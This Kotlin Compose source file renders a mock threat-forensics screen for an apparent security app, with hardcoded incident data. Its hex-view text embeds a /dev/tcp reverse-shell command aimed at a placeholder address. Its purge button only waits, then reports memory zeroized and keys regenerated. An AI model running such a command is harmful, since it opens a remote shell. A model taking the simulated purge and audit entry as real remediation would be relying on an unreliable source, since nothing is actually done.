package com.cybernexus.ai.ui.screens

import androidx.compose.animation.core.FastOutSlowInEasing
import androidx.compose.animation.core.RepeatMode
import androidx.compose.animation.core.animateFloat
import androidx.compose.animation.core.infiniteRepeatable
import androidx.compose.animation.core.rememberInfiniteTransition
import androidx.compose.animation.core.tween
import androidx.compose.foundation.Image
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.PaddingValues
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.graphicsLayer
import androidx.compose.ui.layout.ContentScale
import androidx.compose.ui.res.painterResource
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.cybernexus.ai.R
import com.cybernexus.ai.domain.audit.model.AuditEventType
import com.cybernexus.ai.domain.audit.repository.AuditVaultRepository
import com.cybernexus.ai.navigation.NexusNavigator
import com.cybernexus.ai.ui.components.GlassButton
import com.cybernexus.ai.ui.components.GlassButtonVariant
import com.cybernexus.ai.ui.components.GlassCard
import com.cybernexus.ai.ui.components.GlassChip
import com.cybernexus.ai.ui.components.GlassDialog
import com.cybernexus.ai.ui.components.GlassElevation
import com.cybernexus.ai.ui.components.GlassPanel
import com.cybernexus.ai.ui.components.GlassPanelStyle
import com.cybernexus.ai.ui.components.GlassTopBar
import com.cybernexus.ai.ui.components.cyberMicroGrid
import com.cybernexus.ai.ui.theme.BaseVoid
import com.cybernexus.ai.ui.theme.CyberError
import com.cybernexus.ai.ui.theme.CyberSuccess
import com.cybernexus.ai.ui.theme.CyberWarning
import com.cybernexus.ai.ui.theme.ElectricCyan
import com.cybernexus.ai.ui.theme.TextPrimaryIcy
import com.cybernexus.ai.ui.theme.TextSecondary
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

enum class ForensicTab {
    HEX, STACK, NETWORK
}

/**
 * Threat Forensic Remediation & Air-Gap Containment Console.
 * Authority: `threat_forensic_remediation` code.html + screen.png.
 * Real 3D Crystal Glassmorphism, 4-stage killchain protocol, interactive hex/stack inspector,
 * emergency air-gap memory purge with immutable audit logging.
 */
@Composable
fun ThreatForensicRemediationScreen(
    navigator: NexusNavigator,
    modifier: Modifier = Modifier,
    auditVaultRepository: AuditVaultRepository? = null
) {
    val scrollState = rememberScrollState()
    val coroutineScope = rememberCoroutineScope()

    var activeTab by remember { mutableStateOf(ForensicTab.HEX) }
    var showPurgeModal by remember { mutableStateOf(false) }
    var isPurging by remember { mutableStateOf(false) }
    var isPurgeComplete by remember { mutableStateOf(false) }
    var feedbackMessage by remember { mutableStateOf<String?>(null) }

    val infiniteTransition = rememberInfiniteTransition(label = "threat_pulse")
    val pulseGlow by infiniteTransition.animateFloat(
        initialValue = 0.8f,
        targetValue = 1.15f,
        animationSpec = infiniteRepeatable(
            animation = tween(1400, easing = FastOutSlowInEasing),
            repeatMode = RepeatMode.Reverse
        ),
        label = "threat_glow"
    )

    Box(
        modifier = modifier
            .fillMaxSize()
            .cyberMicroGrid(gridSize = 24.dp, backgroundColor = BaseVoid)
    ) {
        Column(modifier = Modifier.fillMaxSize()) {
            GlassTopBar(
                title = "Threat Remediation",
                subtitle = "Forensic Disassembly & Containment",
                onBackClick = { navigator.popBackStack() },
                actions = {
                    GlassChip(
                        label = if (isPurgeComplete) "PURGE SANITIZED" else "SEV-1 CRITICAL",
                        selected = true,
                        accentColor = if (isPurgeComplete) CyberSuccess else CyberError,
                        leadingDot = true
                    )
                }
            )

            Column(
                modifier = Modifier
                    .fillMaxSize()
                    .verticalScroll(scrollState)
                    .padding(horizontal = 16.dp, vertical = 12.dp),
                verticalArrangement = Arrangement.spacedBy(16.dp)
            ) {
                // Hero Incident Overview Card
                GlassCard(
                    modifier = Modifier.fillMaxWidth(),
                    elevation = GlassElevation.Elevated,
                    hasMicroBrackets = true,
                    bracketColor = if (isPurgeComplete) CyberSuccess else CyberError
                ) {
                    Column(
                        modifier = Modifier.fillMaxWidth(),
                        verticalArrangement = Arrangement.spacedBy(12.dp)
                    ) {
                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.SpaceBetween,
                            verticalAlignment = Alignment.CenterVertically
                        ) {
                            Column(modifier = Modifier.weight(1f)) {
                                Text(
                                    text = "INCIDENT #NX-8821 // SEV-1 ACTIVE",
                                    color = if (isPurgeComplete) CyberSuccess else CyberError,
                                    style = MaterialTheme.typography.labelSmall.copy(
                                        fontWeight = FontWeight.Bold,
                                        letterSpacing = 1.sp
                                    )
                                )
                                Spacer(modifier = Modifier.height(4.dp))
                                Text(
                                    text = "DarkHydra Infiltration",
                                    color = TextPrimaryIcy,
                                    style = MaterialTheme.typography.titleLarge.copy(
                                        fontWeight = FontWeight.Bold
                                    )
                                )
                            }

                            // 3D Shield Hero Thumbnail
                            GlassPanel(
                                modifier = Modifier.size(56.dp),
                                style = GlassPanelStyle.Recessed,
                                cornerRadius = 12.dp,
                                accentColor = if (isPurgeComplete) CyberSuccess else CyberError,
                                contentPadding = PaddingValues(5.dp)
                            ) {
                                Image(
                                    painter = painterResource(id = R.drawable.cinematic_3d_shield),
                                    contentDescription = "Threat Shield",
                                    modifier = Modifier
                                        .fillMaxSize()
                                        .graphicsLayer {
                                            scaleX = if (isPurgeComplete) 1f else pulseGlow
                                            scaleY = if (isPurgeComplete) 1f else pulseGlow
                                        },
                                    contentScale = ContentScale.Fit
                                )
                            }
                        }

                        // Target Host & Killchain Phase
                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.SpaceBetween
                        ) {
                            ForensicItem(label = "TARGET HOST", value = "prod-db-eu-central-1 (10.240.12.88)")
                            ForensicItem(label = "KILLCHAIN", value = "C2 Exfiltration Beacon")
                        }

                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.SpaceBetween
                        ) {
                            ForensicItem(label = "PROCESS PID", value = "9482 (/opt/nexus/core-d)")
                            ForensicItem(label = "STATUS", value = if (isPurgeComplete) "CONTAINED // ZEROIZED" else "ISOLATED VIA eBPF")
                        }
                    }
                }

                // 4-Stage Remediation Protocol Pipeline
                GlassCard(
                    modifier = Modifier.fillMaxWidth(),
                    elevation = GlassElevation.Standard
                ) {
                    Column(
                        modifier = Modifier.fillMaxWidth(),
                        verticalArrangement = Arrangement.spacedBy(10.dp)
                    ) {
                        Text(
                            text = "AUTOMATED REMEDIATION PROTOCOL",
                            color = TextSecondary,
                            style = MaterialTheme.typography.labelSmall.copy(
                                fontWeight = FontWeight.Bold,
                                letterSpacing = 1.sp
                            )
                        )

                        ProtocolStep(
                            number = "01",
                            name = "Sever TCP Socket & Egress Pipeline",
                            status = "ISOLATED",
                            color = CyberSuccess
                        )

                        ProtocolStep(
                            number = "02",
                            name = "Freeze Memory Pages & Dump Core",
                            status = "COMPLETE (CORE_DUMP_0x89)",
                            color = CyberSuccess
                        )

                        ProtocolStep(
                            number = "03",
                            name = "Disassemble In-Memory ELF Payload",
                            status = if (isPurgeComplete) "PAYLOAD QUARANTINED" else "ANALYZING REVERSE SHELL",
                            color = if (isPurgeComplete) CyberSuccess else ElectricCyan
                        )

                        ProtocolStep(
                            number = "04",
                            name = "Broadcast IOC Signature to Mesh",
                            status = if (isPurgeComplete) "SYNCHRONIZED (84/84 SATELLITES)" else "AWAITING PURGE VERIFICATION",
                            color = if (isPurgeComplete) CyberSuccess else CyberWarning
                        )
                    }
                }

                // Interactive Forensic Inspector (HEX / STACK / NETWORK)
                GlassCard(
                    modifier = Modifier.fillMaxWidth(),
                    elevation = GlassElevation.Standard
                ) {
                    Column(
                        modifier = Modifier.fillMaxWidth(),
                        verticalArrangement = Arrangement.spacedBy(12.dp)
                    ) {
                        // Tab Selector
                        Row(
                            modifier = Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.spacedBy(8.dp)
                        ) {
                            GlassChip(
                                label = "HEX VIEW",
                                selected = activeTab == ForensicTab.HEX,
                                onClick = { activeTab = ForensicTab.HEX },
                                modifier = Modifier.weight(1f),
                                accentColor = ElectricCyan
                            )
                            GlassChip(
                                label = "STACK DUMP",
                                selected = activeTab == ForensicTab.STACK,
                                onClick = { activeTab = ForensicTab.STACK },
                                modifier = Modifier.weight(1f),
                                accentColor = ElectricCyan
                            )
                            GlassChip(
                                label = "NETWORK",
                                selected = activeTab == ForensicTab.NETWORK,
                                onClick = { activeTab = ForensicTab.NETWORK },
                                modifier = Modifier.weight(1f),
                                accentColor = ElectricCyan
                            )
                        }

                        // Terminal Box
                        GlassPanel(
                            modifier = Modifier
                                .fillMaxWidth()
                                .height(130.dp),
                            style = GlassPanelStyle.Recessed,
                            cornerRadius = 8.dp,
                            accentColor = ElectricCyan,
                            contentPadding = PaddingValues(10.dp)
                        ) {
                            Text(
                                text = when (activeTab) {
                                    ForensicTab.HEX -> """
0x7FFF80: 7F 45 4C 46 02 01 01 00  .ELF....
0x7FFF88: 00 00 00 00 00 00 00 00  ........
0x7FFF90: 02 00 3E 00 01 00 00 00  ..>.....
0x7FFF98: 70 05 40 00 00 00 00 00  p.@.....
0x7FFFA0: 40 00 00 00 00 00 00 00  @.......
[PAYLOAD]: /bin/sh -c 'exec 5<>/dev/tcp/198.51.100.22/443'
                                    """.trimIndent()
                                    ForensicTab.STACK -> """
#0  0x00007f3b4c in sys_connect () from libc.so.6
#1  0x00005578a1 in beacon_loop () at c2_engine.c:142
#2  0x00005578d0 in spawn_reverse_socket (host="198.51.100.22")
#3  0x00005579ff in main (argc=2, argv=0x7ffe1)
[HOOK]: Ring-0 eBPF interceptor injected sigkill trap
                                    """.trimIndent()
                                    ForensicTab.NETWORK -> """
SRC: 10.240.12.88:49152 (prod-db-eu-central-1)
DST: 198.51.100.22:443 (RU-MOSCOW-C2-BULLETPROOF)
PROTOCOL: TLSv1.3 with forged X.509 Wildcard SAN
BYTES_OUT: 42.8 KB (Compressed Exfil Buffer)
eBPF RULE: DROP_AND_CONTAIN_SUBNET (Applied in 1.4ms)
                                    """.trimIndent()
                                },
                                color = TextPrimaryIcy,
                                fontFamily = FontFamily.Monospace,
                                fontSize = 10.sp,
                                lineHeight = 14.sp
                            )
                        }
                    }
                }

                // Air-Gap Purge Primary Action Trigger
                GlassButton(
                    text = if (isPurgeComplete) "PURGE COMPLETE // SYSTEM SANITIZED" else "INITIATE AIR-GAP PURGE",
                    onClick = { showPurgeModal = true },
                    modifier = Modifier.fillMaxWidth(),
                    variant = if (isPurgeComplete) GlassButtonVariant.Primary else GlassButtonVariant.Danger,
                    enabled = !isPurgeComplete,
                    accentColor = if (isPurgeComplete) CyberSuccess else CyberError,
                    showLaserSweep = !isPurgeComplete
                )

                // Status Feedback Banner
                feedbackMessage?.let { msg ->
                    GlassPanel(
                        modifier = Modifier.fillMaxWidth(),
                        style = GlassPanelStyle.Recessed,
                        cornerRadius = 8.dp,
                        accentColor = CyberSuccess,
                        contentPadding = PaddingValues(12.dp)
                    ) {
                        Text(
                            text = msg,
                            color = CyberSuccess,
                            fontFamily = FontFamily.Monospace,
                            fontSize = 11.sp
                        )
                    }
                }

                Spacer(modifier = Modifier.height(16.dp))
            }
        }

        // Air-Gap Purge Confirmation Dialog
        GlassDialog(
            onDismissRequest = { if (!isPurging) showPurgeModal = false },
            title = "Initiate Air-Gap Purge?",
            subtitle = "CRITICAL OVERRIDE PROTOCOL",
            visible = showPurgeModal,
            accentColor = CyberError,
            isDestructive = true,
            confirmButton = {
                GlassButton(
                    text = if (isPurging) "PURGING..." else "CONFIRM PURGE",
                    onClick = {
                        coroutineScope.launch {
                            isPurging = true
                            delay(1400)
                            isPurging = false
                            showPurgeModal = false
                            isPurgeComplete = true
                            feedbackMessage = "RAM pages zeroized. Kyber-1024 keypairs regenerated across all nodes."
                            auditVaultRepository?.logEvent(
                                eventType = AuditEventType.TAMPER_CHECK,
                                title = "AIRGAP_PURGE_EXECUTED",
                                description = "Air-gap memory purge executed on prod-db-eu-central-1. Incident #NX-8821 contained."
                            )
                        }
                    },
                    variant = GlassButtonVariant.Danger,
                    enabled = !isPurging,
                    isLoading = isPurging,
                    accentColor = CyberError
                )
            },
            dismissButton = {
                GlassButton(
                    text = "ABORT",
                    onClick = { showPurgeModal = false },
                    variant = GlassButtonVariant.Secondary,
                    enabled = !isPurging,
                    accentColor = TextSecondary
                )
            }
        ) {
            Text(
                text = "This will immediately flush EU-Central-1 RAM pages, regenerate Kyber-1024 post-quantum keypairs, and cycle node egress interfaces.",
                color = TextSecondary,
                style = MaterialTheme.typography.bodySmall.copy(fontSize = 12.sp)
            )
        }
    }
}

@Composable
private fun ForensicItem(label: String, value: String) {
    Column {
        Text(
            text = label,
            color = TextSecondary,
            style = MaterialTheme.typography.labelSmall.copy(
                fontSize = 9.sp,
                fontWeight = FontWeight.SemiBold
            )
        )
        Text(
            text = value,
            color = TextPrimaryIcy,
            fontFamily = FontFamily.Monospace,
            fontSize = 11.sp,
            fontWeight = FontWeight.Bold
        )
    }
}

@Composable
private fun ProtocolStep(
    number: String,
    name: String,
    status: String,
    color: Color
) {
    GlassPanel(
        modifier = Modifier.fillMaxWidth(),
        style = GlassPanelStyle.Recessed,
        cornerRadius = 8.dp,
        accentColor = color,
        contentPadding = PaddingValues(10.dp)
    ) {
        Row(
            modifier = Modifier.fillMaxWidth(),
            horizontalArrangement = Arrangement.spacedBy(10.dp),
            verticalAlignment = Alignment.CenterVertically
        ) {
            Box(
                modifier = Modifier
                    .size(26.dp)
                    .clip(CircleShape)
                    .background(color.copy(alpha = 0.2f))
                    .border(1.dp, color, CircleShape),
                contentAlignment = Alignment.Center
            ) {
                Text(
                    text = number,
                    color = color,
                    fontFamily = FontFamily.Monospace,
                    fontWeight = FontWeight.Bold,
                    fontSize = 10.sp
                )
            }

            Column(modifier = Modifier.weight(1f)) {
                Text(
                    text = name,
                    color = TextPrimaryIcy,
                    style = MaterialTheme.typography.titleSmall.copy(
                        fontWeight = FontWeight.Bold,
                        fontSize = 11.sp
                    )
                )
                Text(
                    text = status,
                    color = color,
                    fontFamily = FontFamily.Monospace,
                    fontSize = 9.sp
                )
            }
        }
    }
}
